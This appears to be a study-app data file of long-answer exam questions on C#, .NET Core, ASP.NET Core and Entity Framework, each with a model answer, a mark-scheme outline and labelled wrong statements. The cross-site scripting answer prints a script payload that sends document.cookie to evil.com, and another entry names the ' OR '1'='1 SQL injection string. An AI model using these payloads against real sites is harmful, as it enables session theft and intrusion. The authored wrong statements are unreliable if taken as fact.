/* Long-answer (10-mark) data for the NCC arcade.
   Source: data/qbank.js questions + data/answers.js model answers.
   skel = the mark scheme's shape moves in answer order; wrong = plausible
   statements that do NOT belong in this answer (authored, not generated). */
window.LONG_DATA = [
 {
  "id": "ncc-1",
  "u": 1,
  "marks": 10,
  "q": "Define lambda expression. Distinguish between expression lambda and statement lambda. Write a program for asynchronous file read. List the benefits of Async and Await.",
  "skel": [
   "Define lambda as anonymous function for delegates",
   "Expression lambda returns; statement lambda uses braces",
   "Write async method with ReadToEndAsync",
   "Five benefits of async/await",
   "Close on thread release during I/O"
  ],
  "wrong": [
   "Use Thread.Sleep inside the async method to wait for the file",
   "An expression lambda must use braces and an explicit return",
   "await starts a new OS thread for the file read"
  ],
  "how": "Three blocks: definition plus two-line comparison, then one short ReadToEndAsync program, then five benefit bullets. Spend the marks on the program, not the prose.",
  "ans": "• Lambda expression — an anonymous function written as (parameters) => body, used to create a delegate or LINQ predicate without a named method.\n• Expression lambda — body is one expression whose value is returned: x => x * 2, or nums.Where(n => n % 2 == 0).\n• Statement lambda — body is a block with braces, several statements and an explicit return: (a, b) => { var s = a + b; return s; }.\nAsynchronous file read:\nusing System.IO;\nasync Task<string> ReadAsync() {\n  using var sr = new StreamReader(\"data.txt\");\n  return await sr.ReadToEndAsync();\n}\n// string text = await ReadAsync();\nThe compiler turns each await into a state machine: the thread returns to the pool until the read completes, then execution resumes.\nBenefits of async/await:\n1. Frees the request thread, so the server handles more users.\n2. Keeps the UI responsive during slow work.\n3. Simpler and safer than callbacks or Begin/End pairs.\n4. Scales I/O-bound work without extra threads.\n5. Exceptions propagate normally through try/catch, and code reads top to bottom."
 },
 {
  "id": "ncc-13",
  "u": 1,
  "marks": 10,
  "q": "What is the difference between abstract class, interface, and sealed class? When would you use each? Write a program demonstrating the use of abstract class with abstract methods and sealed class to prevent inheritance.",
  "skel": [
   "Abstract: no instance, shared code, single inheritance",
   "Interface: contract only, many implementations",
   "Sealed: blocks derivation, why you would",
   "Program: abstract Shape with abstract Area",
   "Sealed Square and the CS0509 error line"
  ],
  "wrong": [
   "An interface can declare fields and a constructor for its implementers",
   "A sealed class cannot implement an interface",
   "An abstract class can be instantiated once every method is overridden"
  ],
  "how": "Three short definitions with a use case each, then one program covering abstract and sealed. Write the CS0509 error line as a comment — it proves the point.",
  "ans": "• Abstract class — cannot be instantiated; may hold fields, constructors, implemented methods and abstract members. Single inheritance only. Use it for an \"is-a\" family that shares code (Shape → Circle, Square).\n• Interface — a pure contract of members with no state (default implementations allowed since C# 8). A class may implement many. Use it for a capability across unrelated types (IDisposable, IComparable).\n• Sealed class — cannot be inherited; the compiler forbids derivation. Use it to protect behaviour from tampering, guarantee immutability (string), avoid virtual dispatch cost, or mark a design as finished.\nProgram:\nabstract class Shape {\n  public abstract double Area();\n  public void Show() => Console.WriteLine($\"Area = {Area():F2}\");\n}\nclass Circle : Shape {\n  public double R; public Circle(double r) => R = r;\n  public override double Area() => Math.PI * R * R;\n}\nsealed class Square : Shape { public override double Area() => 4; }\n// class Big : Square { }   // error CS0509: cannot derive from sealed type\nShape s = new Circle(2); s.Show();   // Area = 12.57, via polymorphism\nThe abstract member forces every subclass to implement Area, while Show stays shared."
 },
 {
  "id": "ncc-27",
  "u": 1,
  "marks": 10,
  "q": "Distinguish between collection and generics. What are named and positional attribute parameters? Write a program to create your own exception when the user gives subject name than “C#”.",
  "skel": [
   "Collection stores object, generics store T",
   "Boxing, casting, compile-time safety",
   "Positional = constructor args; named = properties",
   "Custom exception deriving from Exception",
   "Throw when subject is not C#, catch it"
  ],
  "wrong": [
   "Generics store every value as object and require a cast on read",
   "Named attribute arguments must be written before positional ones",
   "A custom exception should override Main to report the error"
  ],
  "how": "Three headed blocks of equal size. For the program, derive from Exception, throw on a mismatch, catch the specific type. Do not spend more than a third on part one.",
  "ans": "• Collection — a type holding many objects. Non-generic (ArrayList, Hashtable) stores object, so every value type is boxed on insert and cast on read, and a wrong cast fails only at run time. Generic collections (List<T>, Dictionary<K,V>) are checked at compile time, avoid boxing, and are faster and safer.\n• Generics — write the algorithm once with a type parameter: class Box<T> { public T Value; }, with constraints such as where T : class, new().\nAttribute parameters:\n• Positional — constructor arguments in a fixed order: [Range(1, 120)].\n• Named — properties set after them, optional and order-free: [Range(1, 120, ErrorMessage = \"Invalid\")].\nCustom exception:\nclass SubjectException : Exception {\n  public SubjectException(string m) : base(m) { }\n}\nConsole.Write(\"Subject: \");\nstring s = Console.ReadLine();\ntry {\n  if (s != \"C#\") throw new SubjectException(s + \" is not allowed\");\n  Console.WriteLine(\"Welcome\");\n} catch (SubjectException ex) {\n  Console.WriteLine(ex.Message);\n}\nDeriving from Exception keeps stack traces and lets callers catch it specifically."
 },
 {
  "id": "ncc-41",
  "u": 1,
  "marks": 10,
  "q": "What are the needs for partial class and sealed class? How do you relate delegate with events? State the steps to depl0y .NET core application.",
  "skel": [
   "Partial class: one class across files, why",
   "Sealed class: blocks inheritance, why needed",
   "Delegate is the type, event is the wrapper",
   "Deploy: publish, host, configure, verify"
  ],
  "wrong": [
   "A partial class creates a second class with the same name at runtime",
   "An event can be raised from any class that holds the delegate",
   "Deployment means copying the .cs source files to the server",
   "Sealing a class makes its methods static so they can be called without an instance"
  ],
  "how": "Anchor each part on one keyword: partial=split file, sealed=no inherit, event=encapsulated delegate; close with five deploy steps.",
  "ans": "Partial class - one class written across several files with the partial keyword; the compiler merges the parts into one type. Needed when:\n• generated code (designer, EF scaffold, Razor) must stay separate from hand-written code, so regeneration does not delete your members;\n• a very large class is split between developers.\nRules: same name, namespace and accessibility.\n\nSealed class - cannot be inherited. Needed to stop a finished class being extended, to protect security or invariants (String is sealed), and to drop virtual dispatch. A sealed override blocks further overriding.\n\nDelegate vs event - a delegate is a type-safe reference to a method signature. An event is a delegate field marked event, so outside code can only subscribe (+=) or unsubscribe (-=), never invoke or overwrite it. The declaring class raises it.\n\nDeploy steps - dotnet publish -c Release; copy the publish folder; install the ASP.NET Core Hosting Bundle (or publish self-contained); set connection strings and ASPNETCORE_ENVIRONMENT; create the IIS site with ANCM or Nginx to Kestrel; test HTTPS and the health page."
 },
 {
  "id": "ncc-69",
  "u": 1,
  "marks": 10,
  "q": "Differentiate between struct and enum. Why do we need to handle the exception? Illustrate with an example with your own customized exception.",
  "skel": [
   "Struct: value type, copied, no inheritance",
   "Enum: named constants only",
   "Handle: avoid crash, log, clean up",
   "class MyException : Exception",
   "Throw, catch, finally"
  ],
  "wrong": [
   "A struct is a reference type allocated on the managed heap",
   "An enum can store any string value assigned at runtime",
   "A finally block is unnecessary once the exception is caught"
  ],
  "how": "Struct and enum in contrast lines, three reasons for handling, then the custom exception class plus try/catch.",
  "ans": "Struct - a value type holding data and behaviour: fields, properties, methods, can implement interfaces, cannot inherit or be inherited, is copied on assignment, and lives on the stack or inline in its container. Use it for small values such as Point or Money.\n\nEnum - a distinct value type whose members are named constants of an underlying integral type (int by default): enum Status { Pending = 1, Paid, Shipped }. It has no fields or methods, only names; cast with (int)Status.Paid, parse with Enum.Parse, combine with [Flags]. Use it for a fixed set of choices, not for data.\n\nWhy handle exceptions: an unhandled exception ends the request and can crash the process; handling shows a friendly message, logs the cause, releases resources in finally, keeps data consistent and maps the error to 400, 404 or 500.\n\npublic class InvalidMarksException : Exception {\n    public InvalidMarksException(string m) : base(m) { }\n}\ntry {\n    int marks = 120;\n    if (marks < 0 || marks > 100) throw new InvalidMarksException($\"{marks} is out of range\");\n} catch (InvalidMarksException ex) { Console.WriteLine(ex.Message); }\nfinally { /* release resources */ }"
 },
 {
  "id": "ncc-15",
  "u": 2,
  "marks": 10,
  "q": "Differentiate between .NET, .NET Core, and Mono frameworks. Explain the compilation and execution process of .NET applications covering CLI, MSIL, and CLR. Discuss different hosting models for ASP.NET Core applications: IIS, Nginx, Kestrel, and Docker containerization.",
  "skel": [
   "Framework vs Core vs Mono in a line each",
   "Source → Roslyn → MSIL + metadata → assembly",
   "CLR loads, verifies, JITs to native",
   "CLI = CTS + CLS + VES",
   "Kestrel, IIS in/out of process, Nginx, Docker"
  ],
  "wrong": [
   "Mono is the Windows-only runtime for the original .NET Framework",
   "MSIL runs directly on the CPU, so no JIT compilation happens",
   "Kestrel can only run behind IIS on Windows"
  ],
  "how": "Three headed blocks with a one-line table for the frameworks and a source → IL → JIT arrow. Keep each hosting model to one line so all four fit.",
  "ans": "• .NET Framework — the original Windows-only implementation (to 4.8), installed with Windows, hosting Web Forms, WCF and WPF.\n• .NET Core / .NET 5+ — open-source, cross-platform, modular NuGet packages, side-by-side versions, much faster; the current line.\n• Mono — a third-party reimplementation of .NET Framework for Linux, Android and iOS, which made Xamarin possible; largely superseded by .NET 6+.\nCompilation and execution:\nC# source → Roslyn compiler → MSIL (CIL) plus metadata packed into an assembly (.dll) → at run time the CLR loads it, verifies type safety, JIT-compiles MSIL to native code and executes it. CLI is the umbrella standard: CTS (one type system), CLS (common language subset), VES (execution engine). MSIL is CPU-independent, so one DLL runs anywhere a CLR exists.\nHosting models:\n• Kestrel — the built-in cross-platform server; fast, async, handles HTTPS itself, usually behind a proxy.\n• IIS — in-process (ANCM loads the app inside w3wp, no proxy hop, fastest on Windows) or out-of-process (IIS reverse-proxies to Kestrel and ANCM manages the process).\n• Nginx — Linux reverse proxy: TLS termination, static files, load balancing, then Kestrel.\n• Docker — app plus runtime in an image, run by the container runtime and scaled by Kubernetes."
 },
 {
  "id": "ncc-57",
  "u": 2,
  "marks": 10,
  "q": "What is the purpose of web form? Write a program to demonstrate the concept of collection and generics.",
  "skel": [
   "Web form collects input, posts back, validates",
   "Server controls plus ViewState keep values",
   "List<T> and Dictionary example",
   "Box<T> generic class",
   "No boxing or casts"
  ],
  "wrong": [
   "Web Forms only run on .NET Core and cannot use ViewState",
   "ViewState is stored on the server and keyed by the session id",
   "List<T> boxes every value it stores, unlike ArrayList"
  ],
  "how": "Three lines on purpose and postback, then one program using List<T>, Dictionary and a generic class.",
  "ans": "Web form - the ASP.NET page (.aspx or Razor form) that collects user input. Its purpose: present labelled controls, post the values back to the server (postback), validate them, process them in code-behind and re-render the result. Server controls and ViewState keep values and raise events, so the developer works with properties rather than raw HTML.\n\nProgram - collection and generics together:\nclass Program {\n  static void Main() {\n    List<string> books = new List<string>();          // generic collection\n    books.Add(\"C# in Depth\"); books.Add(\"ASP.NET Core\");\n    Dictionary<string, int> price = new Dictionary<string, int>();\n    price[\"C# in Depth\"] = 900; price[\"ASP.NET Core\"] = 1200;\n\n    foreach (string b in books)\n      Console.WriteLine($\"{b} = Rs {price[b]}\");\n\n    List<int> marks = new List<int> { 40, 55, 72 };\n    int total = 0;\n    foreach (int m in marks) total += m;               // no cast, no boxing\n    Console.WriteLine(total);\n\n    Box<int> box = new Box<int>(5); box.Show();\n  }\n}\nclass Box<T> {\n  private T _v;\n  public Box(T v) { _v = v; }\n  public T Value { get => _v; set => _v = value; }\n  public void Show() => Console.WriteLine(Value);\n}\nList<T> is type-safe and avoids boxing, unlike ArrayList."
 },
 {
  "id": "ncc-71",
  "u": 3,
  "marks": 10,
  "q": "What are the advantages of stateless HTTP in ASP.NET core application? Create a method to insert a record (3, “John , 12000”) onto the table Employee having fields Employeeld(int), Name varchar(200), Salary(int) using Entity Framework.",
  "skel": [
   "Any server can serve any request",
   "No per-user memory, easy to scale",
   "Crash-safe and cache friendly",
   "State must be carried or stored",
   "Add plus SaveChangesAsync"
  ],
  "wrong": [
   "A stateless app must keep the current user in a static field",
   "Session state is required before any request can be served",
   "An EF Core insert needs ExecuteNonQuery with a hand-written INSERT"
  ],
  "how": "Five advantage bullets, one cost line, then the Employee class, DbContext and a six-line insert method.",
  "ans": "Stateless HTTP - each request carries everything the server needs, and the server keeps no memory of earlier requests.\nAdvantages:\n• Scalability - any server in the farm can serve any request, so load balancers add nodes freely.\n• Low server memory; no per-user session objects to replicate.\n• Resilience - a crashed node loses nothing, the client simply retries.\n• Caching and CDN friendliness; GET responses can be cached.\n• Simpler testing, debugging and REST API design, with clean client-server separation.\nCost: state must be carried (cookie, token, hidden field) or stored (session, cache, database).\n\nInsert with EF Core:\npublic class Employee { public int EmployeeId { get; set; } public string Name { get; set; } public int Salary { get; set; } }\npublic class AppDbContext : DbContext {\n    public AppDbContext(DbContextOptions<AppDbContext> o) : base(o) { }\n    public DbSet<Employee> Employees => Set<Employee>();\n}\npublic async Task<int> AddJohn() {\n    var e = new Employee { EmployeeId = 3, Name = \"John\", Salary = 12000 };\n    _db.Employees.Add(e);\n    return await _db.SaveChangesAsync();   // 1 row inserted\n}\nSaveChanges generates INSERT INTO Employee VALUES (3,'John',12000)."
 },
 {
  "id": "ncc-2",
  "u": 4,
  "marks": 10,
  "q": "What is the process to capture Razor output? Explain the ASP.NET Core features to dynamically generate HTML content using C# and send it to the client, separating the application’s concern.",
  "skel": [
   "Define Razor as .cshtml template with @C#",
   "Capture: find view, render into StringWriter",
   "Show the render-to-string method",
   "List layouts, partials, tag helpers, view components",
   "Close on separation of concerns"
  ],
  "wrong": [
   "Return the .cshtml file directly from the controller as a static file",
   "Build HTML by calling Response.Write for every tag",
   "Razor views can only contain HTML, with no C# code"
  ],
  "how": "Answer in three blocks: what Razor does, the render-to-string steps with a four-line method, then the feature list. Add the request → view → HTML arrow.",
  "ans": "Razor is the server-side templating engine that turns a .cshtml file (HTML plus C# after @) into an HTML string written to the response.\nCapturing Razor output means rendering a view to a string instead of the response:\n• Inject IRazorViewEngine, ITempDataProvider and the current ActionContext.\n• var v = _engine.FindView(ctx, \"Invoice\", false).View;\n• Render it into a StringWriter using a ViewContext.\n• return sw.ToString();\npublic async Task<string> RenderAsync(object model) {\n  using var sw = new StringWriter();\n  await _view.RenderAsync(new ViewContext(_ctx, _view, _vd, _td, sw, model, new ExpandoObject()));\n  return sw.ToString();\n}\nThis is how e-mail bodies and PDFs are produced from the same view.\nFeatures that generate HTML dynamically:\n• Strongly typed views: @model Student, @Model.Name, @foreach, @if.\n• Layouts (_Layout.cshtml, @RenderBody, @RenderSection) give every page one shell.\n• Partial views, <partial name=\"_Card\" /> and View Components reuse blocks.\n• Tag Helpers (asp-for, asp-action) emit correct HTML, names and URLs.\nSeparation of concerns: the controller supplies data, the view renders markup, so a designer edits .cshtml without touching C#."
 },
 {
  "id": "ncc-14",
  "u": 4,
  "marks": 10,
  "q": "What are different Action Result Types in ASP.NET Core MVC? Explain with examples. Design an API Controller that returns JSON response for a Product entity (ProductId, Name, Price, Category) with GET, POST, PUT, and DELETE operations.",
  "skel": [
   "Results: View, Json, Content, File, Redirect",
   "Status results: Ok, NotFound, BadRequest, NoContent",
   "ControllerBase with [ApiController] and route",
   "GET, POST returning CreatedAtAction",
   "PUT checks id and returns 204; DELETE 404 or 204"
  ],
  "wrong": [
   "Return View() from an [ApiController] action to serialise JSON",
   "POST should return 204 because the client already has the data",
   "DELETE returns 200 with the deleted entity by convention"
  ],
  "how": "List results in pairs with their status code, then one compact controller with the four verbs. Match POST to 201 and PUT/DELETE to 204.",
  "ans": "Action results are what an action returns; ASP.NET Core executes them to build the response.\n• View()/ViewResult — renders a .cshtml. PartialView() — fragment only.\n• Json()/JsonResult — serialised JSON. Content() — plain text or HTML string.\n• File() — bytes or stream with a content type. Redirect()/RedirectToAction() — 302.\n• Ok(), NotFound(), BadRequest(), NoContent(), StatusCode() — raw HTTP codes.\n• Challenge() — 401 through the authentication handler. EmptyResult — no body.\nAPI controller for Product(ProductId, Name, Price, Category):\n[ApiController]\n[Route(\"api/[controller]\")]\npublic class ProductsController : ControllerBase {\n  private readonly AppDbContext _db;\n  public ProductsController(AppDbContext db) => _db = db;\n\n  [HttpGet] public async Task<IActionResult> GetAll() =>\n      Ok(await _db.Products.ToListAsync());\n  [HttpGet(\"{id:int}\")] public async Task<IActionResult> Get(int id) {\n    var p = await _db.Products.FindAsync(id);\n    return p == null ? NotFound() : Ok(p);\n  }\n  [HttpPost] public async Task<IActionResult> Post(Product p) {\n    _db.Products.Add(p); await _db.SaveChangesAsync();\n    return CreatedAtAction(nameof(Get), new { id = p.ProductId }, p);   // 201\n  }\n  [HttpPut(\"{id:int}\")] public async Task<IActionResult> Put(int id, Product p) {\n    if (id != p.ProductId) return BadRequest();\n    _db.Entry(p).State = EntityState.Modified;\n    await _db.SaveChangesAsync(); return NoContent();                    // 204\n  }\n  [HttpDelete(\"{id:int}\")] public async Task<IActionResult> Delete(int id) {\n    var p = await _db.Products.FindAsync(id);\n    if (p == null) return NotFound();\n    _db.Products.Remove(p); await _db.SaveChangesAsync(); return NoContent();\n  }\n}\n[ApiController] adds automatic model validation and JSON binding."
 },
 {
  "id": "ncc-28",
  "u": 4,
  "marks": 10,
  "q": "How do you create controller? Illustrate with an example. Describe the procedure of rendering HTML with Razor with scenario.",
  "skel": [
   "Class ends in Controller, derives from Controller",
   "Public methods are actions returning IActionResult",
   "Convention finds Views/Controller/Action.cshtml",
   "View starts with @model, loops with @foreach",
   "Request → routing → action → Razor → HTML"
  ],
  "wrong": [
   "A controller must implement IController instead of deriving from Controller",
   "Razor views cannot contain loops or conditionals",
   "Views are compiled from .html files placed in wwwroot"
  ],
  "how": "Part one: four steps to a controller. Part two: a list scenario with @model and @foreach. Name Views/Student/Index.cshtml explicitly.",
  "ans": "Creating a controller:\n1. Add a class under Controllers whose name ends in Controller (dotnet new mvc, or Add → Controller → MVC Controller Empty).\n2. Derive it from Controller.\n3. Every public method is an action and returns an IActionResult.\n4. The URL comes from routing: /Student/Details/5 by convention, or [Route(\"students/{id:int}\")].\npublic class StudentController : Controller {\n  public IActionResult Index() => View(_db.Students.ToList());\n  public IActionResult Details(int id) => View(_db.Students.Find(id));\n}\nRendering HTML with Razor — scenario: show a student list.\n• Model: public class Student { public int Id { get; set; } public string Name { get; set; } }\n• The action passes it: return View(students); and convention looks for Views/Student/Index.cshtml.\n• The view declares and uses it:\n@model IEnumerable<Student>\n<ul>\n@foreach (var s in students) { <li>@s.Id — @s.Name</li> }\n</ul>\n• @ encodes output, @{ } runs statements, @if chooses markup, and _Layout supplies the shell through @RenderBody.\nFlow: request → routing → action builds the model → Razor compiles to C# → HTML written to the response."
 },
 {
  "id": "ncc-3",
  "u": 5,
  "marks": 10,
  "q": "Why do we need ORM? List the components of ADO.NET. Assume a database with a relation BOOK(ID, NAME, PRICE). Write a function to fetch a list of books having price more than 1000 using ADO.NET.",
  "skel": [
   "Define ORM as object-to-table mapper",
   "Five reasons an ORM is needed",
   "List Connection, Command, Reader, Adapter, DataSet",
   "Write parameterised SELECT with Price > @p",
   "Loop reader into List<Book>"
  ],
  "wrong": [
   "An ORM removes the need to design a database schema",
   "ExecuteScalar returns a DataTable with all rows",
   "Concatenate the price into the SQL string to filter books"
  ],
  "how": "Split marks evenly: ORM need bullets, ADO.NET component list, then one parameterised SELECT function. Write the @p parameter first, code second.",
  "ans": "ORM (Object-Relational Mapper) maps C# classes to tables and objects to rows, so the developer writes LINQ instead of SQL.\nWhy we need it:\n• Less boilerplate — no manual connection, command and reader code.\n• Type safety and compile-time checking instead of string SQL.\n• Handles relationships, loading strategies and change tracking.\n• Database independence and Code-First migrations.\n• Parameterises automatically, reducing SQL injection.\nADO.NET components: Connection, Command, DataReader, DataAdapter, DataSet, DataTable and Transaction.\nFunction to fetch books priced above 1000:\npublic List<Book> GetCostly() {\n  var list = new List<Book>();\n  using var con = new SqlConnection(cs);\n  using var cmd = new SqlCommand(\"SELECT ID, Name, Price FROM BOOK WHERE Price > @p\", con);\n  cmd.Parameters.AddWithValue(\"@p\", 1000);\n  con.Open();\n  using var r = cmd.ExecuteReader();\n  while (r.Read())\n    list.Add(new Book { ID = (int)r[\"ID\"], Name = r[\"Name\"].ToString(), Price = (decimal)r[\"Price\"] });\n  return list;\n}\nExecuteReader is connected and forward-only, so the connection stays open inside the using block."
 },
 {
  "id": "ncc-29",
  "u": 5,
  "marks": 10,
  "q": "List some advantages of Entity Framework over ADO.NET. Assume a database named “IOST” with a table FACULTY(Course_Name, CourseID, No_of_Semester, fee). Insert some records using ADO.NET and retrive the fee of records having name CSIT.",
  "skel": [
   "EF: no SQL, LINQ, type safe",
   "Change tracking, relationships, migrations",
   "INSERT loop with four parameters",
   "SELECT fee WHERE Course_Name = @n",
   "ExecuteReader then loop r.Read"
  ],
  "wrong": [
   "Entity Framework requires hand-written SQL for every insert",
   "ADO.NET commands cannot take parameters, so values must be concatenated",
   "ExecuteScalar returns a DataTable containing the result rows"
  ],
  "how": "Half the page on EF advantages, then one parameterised INSERT loop and one parameterised SELECT. Reuse the same connection object for both.",
  "ans": "Advantages of Entity Framework over ADO.NET:\n• No hand-written SQL or manual mapping — entities and DbSet<T> instead.\n• LINQ gives compile-time checking instead of strings.\n• Change tracking with SaveChanges as a unit of work.\n• Relationships through navigation properties, loaded with Include or lazily.\n• Code-First migrations keep the schema in version control.\n• Provider independence: one API for SQL Server, PostgreSQL, SQLite.\n• Parameterised by default, so SQL injection risk drops, and async APIs throughout.\nInsert into FACULTY (ADO.NET):\nusing var con = new SqlConnection(cs); con.Open();\nstring ins = \"INSERT INTO FACULTY(Course_Name,CourseID,No_of_Semester,fee) VALUES(@n,@c,@s,@f)\";\nforeach (var f in list) {\n  using var cmd = new SqlCommand(ins, con);\n  cmd.Parameters.AddWithValue(\"@n\", f.Name);\n  cmd.Parameters.AddWithValue(\"@c\", f.Id);\n  cmd.Parameters.AddWithValue(\"@s\", f.Sem);\n  cmd.Parameters.AddWithValue(\"@f\", f.Fee);\n  cmd.ExecuteNonQuery();\n}\nRetrieve the fee for CSIT:\nusing var q = new SqlCommand(\"SELECT fee FROM FACULTY WHERE Course_Name=@n\", con);\nq.Parameters.AddWithValue(\"@n\", \"CSIT\");\nusing var r = q.ExecuteReader();\nwhile (r.Read()) Console.WriteLine(r[\"fee\"]);"
 },
 {
  "id": "ncc-39",
  "u": 5,
  "marks": 10,
  "q": "How do you cache the information of the client and what are its uses? Create a table named BAG(ID, Brand, Price, Date). Perform the following operations using Entity Framework Core.",
  "skel": [
   "Cookies: 4KB, sent every request, HttpOnly",
   "Uses: login, preferences, cart id",
   "Update: Where year 2022, set Price 2000",
   "Delete: Where year 1981, RemoveRange",
   "Select Brand where Price > 500"
  ],
  "wrong": [
   "A cookie can hold up to 4 MB of data per site",
   "Cookies are stored on the server and pushed to the browser on each request",
   "EF Core RemoveRange only works with raw SQL statements"
  ],
  "how": "Half a page on cookies and uses, then three short EF blocks: update, delete, project. Name ExecuteUpdate only as an alternative.",
  "ans": "Client information is cached in the browser: cookies (a key/value of about 4KB sent with every request; Response.Cookies.Append(\"theme\", \"dark\", new CookieOptions { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Lax })), query strings, hidden fields, and localStorage/sessionStorage for larger non-sensitive data (5-10MB, JavaScript only).\nUses: keeping the login ticket, remembering theme or language, holding a cart id, tracking a dismissed banner, and avoiding repeated server calls. Response caching also cuts latency and bandwidth.\nEF Core on BAG(ID, Brand, Price, Date):\npublic class Bag { public int ID { get; set; } public string Brand { get; set; }\n  public decimal Price { get; set; } public DateTime Date { get; set; } }\n// 1. Update the price to 2000 where published in 2022\nvar upd = await _db.Bags.Where(b => b.Date.Year == 2022).ToListAsync();\nupd.ForEach(b => b.Price = 2000);\nawait _db.SaveChangesAsync();\n// faster, no tracking: .ExecuteUpdateAsync(s => s.SetProperty(b => b.Price, 2000))\n// 2. Delete the books published in 1981\nvar del = _db.Bags.Where(b => b.Date.Year == 1981);\n_db.Bags.RemoveRange(del);\nawait _db.SaveChangesAsync();\n// 3. Retrieve the brand of books priced above 500\nvar brands = await _db.Bags.Where(b => b.Price > 500)\n                           .Select(b => b.Brand).ToListAsync();\nChange tracking means property edits are saved by SaveChanges without calling Update."
 },
 {
  "id": "ncc-40",
  "u": 6,
  "marks": 10,
  "q": "How do you manage state on stateless HTTP? How do you validate form using JQuery? Describe with your own assumptions.",
  "skel": [
   "HTTP is stateless, so state is carried or stored",
   "Client: query, hidden, cookie, localStorage, JWT",
   "Server: Session, TempData, ViewData, Cache",
   "Login sets a cookie and stores the session",
   "jQuery: flag, checks, preventDefault"
  ],
  "wrong": [
   "HTTP keeps the user's data between requests unless the session expires",
   "ViewData survives a redirect to another action",
   "Client-side jQuery validation removes the need for server checks"
  ],
  "how": "Two halves: state techniques grouped client and server with the login pattern, then one submit handler. Keep the code to eight lines.",
  "ans": "HTTP is stateless: each request is independent, so the server cannot tell that two requests came from the same user. State is therefore carried by the client or stored on the server under an identifier.\nClient-side: query string (?page=2), hidden fields, cookies (session id, auth ticket — set HttpOnly, Secure, SameSite), localStorage/sessionStorage, and a JWT held in memory.\nServer-side: Session (per user, SessionId cookie, AddSession/UseSession), TempData (survives one redirect), ViewData/ViewBag (one request), Cache (application-wide), HttpContext.Items (one request).\nPattern: on login the server creates a session, sets an HttpOnly cookie and stores the cart in the session store; every later request sends the cookie and the server reloads the state.\njQuery validation (registration form):\n$(\"#reg\").on(\"submit\", function (e) {\n  var ok = true;\n  $(\"#reg input[required]\").each(function () {\n    if ($.trim($(this).val()) === \"\") { $(this).addClass(\"err\"); ok = false; }\n  });\n  if ($(\"#email\").val().indexOf(\"@\") < 0) ok = false;\n  if ($(\"#pwd\").val().length < 6) ok = false;\n  if (!ok) { e.preventDefault(); $(\"#msg\").text(\"Check the form\"); }\n});\nThe server repeats every rule with data annotations and ModelState.IsValid."
 },
 {
  "id": "ncc-58",
  "u": 8,
  "marks": 10,
  "q": "Explain the uses of cookies. What types of vulnerabilities can occur in web application? Show the case of Cross-site Scripting attack.",
  "skel": [
   "Cookies: session id, auth, cart, theme",
   "Set HttpOnly, Secure, SameSite",
   "Vulnerability list: XSS, SQLi, CSRF, IDOR",
   "XSS: comment box stores a script tag",
   "Defence: encode output, no Html.Raw"
  ],
  "wrong": [
   "The Secure flag stops JavaScript from reading a cookie",
   "Output encoding is unnecessary once input validation is in place",
   "A session id can only be stored in a cookie, never in a URL"
  ],
  "how": "Cookies as five uses plus a safe-set line, a fast vulnerability list, then the stored-XSS payload and fix.",
  "ans": "Cookies - small name-value text (4 KB maximum) the server sends in Set-Cookie and the browser returns on every request to that domain.\nUses: session ID so a stateless protocol remembers the user; authentication ticket and remember-me; shopping cart for anonymous visitors; theme and language preference; consent flags; analytics and A/B tracking.\nSet safely: Response.Cookies.Append(\"theme\", \"dark\", new CookieOptions { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Strict });\n\nVulnerabilities that can occur: XSS, SQL injection, CSRF, open redirect, broken access control/IDOR, insecure deserialization, sensitive data exposure, clickjacking, misconfiguration, weak authentication.\n\nXSS case - a comment box stores raw input. The attacker posts:\n<script>fetch('http://evil.com?c='+document.cookie)</script>\nIf the view renders it with @Html.Raw(comment) instead of encoded output, the script runs in every visitor's browser and steals the session cookie.\nDefence: Razor output encoding, never Html.Raw on user data, input validation, HttpOnly cookies, Content-Security-Policy."
 },
 {
  "id": "ncc-59",
  "u": 9,
  "marks": 10,
  "q": "Describe any two hosting models for core application. Design a client side validation application using jquery for taking input data from student in Library Management System, assume your own assumptions.",
  "skel": [
   "In-process: inside IIS worker, no proxy hop",
   "Out-of-process: IIS to Kestrel on a port",
   "Form: name, email, membership",
   "jQuery checks, preventDefault on error",
   "Server still re-validates"
  ],
  "wrong": [
   "In-process hosting proxies each request to a separate Kestrel process",
   "Out-of-process hosting runs the application inside the IIS worker process",
   "Client-side validation is enough, so the server can skip re-checking"
  ],
  "how": "Two hosting models as a contrast pair, then one jQuery submit handler checking three library fields.",
  "ans": "Two hosting models:\n• In-process - the application runs inside the IIS worker process (w3wp) through the ASP.NET Core Module; requests never leave the process, so it is faster and needs less configuration. Set by <AspNetCoreHostingModel>InProcess</AspNetCoreHostingModel>.\n• Out-of-process - IIS with ANCM reverse-proxies requests to a separate Kestrel process on localhost:5000. The app is isolated from IIS, restarts independently, and the same build runs behind Nginx on Linux. It costs one extra hop.\n\nClient-side validation for a Library Management System student form:\n$(\"#frm\").on(\"submit\", function (e) {\n  var name = $(\"#name\").val().trim(), email = $(\"#email\").val(), bad = 0;\n  if (name.length < 3) { $(\"#eName\").text(\"Name needs 3+ characters\"); bad++; }\n  if (!/^[^@]+@[^@]+\\.[a-z]{2,}$/i.test(email)) { $(\"#eEmail\").text(\"Invalid email\"); bad++; }\n  if (!$(\"#chk\").is(\":checked\")) { $(\"#eChk\").text(\"Accept library rules\"); bad++; }\n  if (bad) e.preventDefault();\n});\nWith unobtrusive validation you instead annotate the model with [Required] and [EmailAddress] and include _ValidationScriptsPartial, which generates the same rules. Client checks are UX only - the controller still tests ModelState.IsValid."
 },
 {
  "id": "ncc-70",
  "u": 9,
  "marks": 10,
  "q": "Explain the procedure for building, running, and deploying .NET core applications. Write a program to show the possibility of SQL injection attack.",
  "skel": [
   "new, restore, build, run, test",
   "publish -c Release, then host",
   "Env vars and migrations",
   "Concatenated query plus ' OR '1'='1",
   "Parameterised fix"
  ],
  "wrong": [
   "dotnet run produces the Release build used for production",
   "SQL injection is impossible once the query is inside a stored procedure",
   "Escaping quotes by hand is the recommended fix for SQL injection"
  ],
  "how": "Number the seven commands, then six lines of vulnerable code with the crafted input and the fixed version.",
